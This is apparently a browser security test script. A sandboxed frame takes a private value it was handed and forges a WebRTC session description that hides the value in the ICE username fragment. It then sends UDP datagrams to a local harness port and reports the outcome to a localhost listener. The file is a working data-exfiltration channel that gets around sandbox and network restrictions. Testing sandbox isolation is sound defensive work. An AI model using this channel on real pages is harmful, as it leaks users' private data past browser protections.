// A sandboxed frame has a process of its own. A call speaks UDP, and the page chooses part of what its first datagrams
// carry: here the private answer it was handed.
const HZ = "http://127.0.0.1:__HZ__";
const say = (what) => fetch(`${HZ}/seen/${encodeURIComponent(what)}`, { mode: "no-cors" }).catch(() => {});
onmessage = async ({ data }) => {
  try {
    const call = new RTCPeerConnection();
    call.createDataChannel("x");
    const offer = await call.createOffer();
    await call.setLocalDescription(offer);
    say("sandboxed frame: call made");
    const sdp = offer.sdp
      .replace(/a=ice-ufrag:.*/g, `a=ice-ufrag:${data.replace(/[^A-Za-z0-9+/]/g, "+")}`)
      .replace(/a=ice-pwd:.*/g, `a=ice-pwd:${"p".repeat(24)}`)
      .replace(/a=setup:.*/g, "a=setup:active")
      .replace(/a=candidate:.*\r\n/g, "");
    await call.setRemoteDescription({ type: "answer", sdp });
    const candidate = "candidate:1 1 udp 2130706431 127.0.0.1 __UDP__ typ host";
    await call.addIceCandidate({ candidate, sdpMid: "0", sdpMLineIndex: 0 });
  } catch {
    say("sandboxed frame: call refused");
  }
};
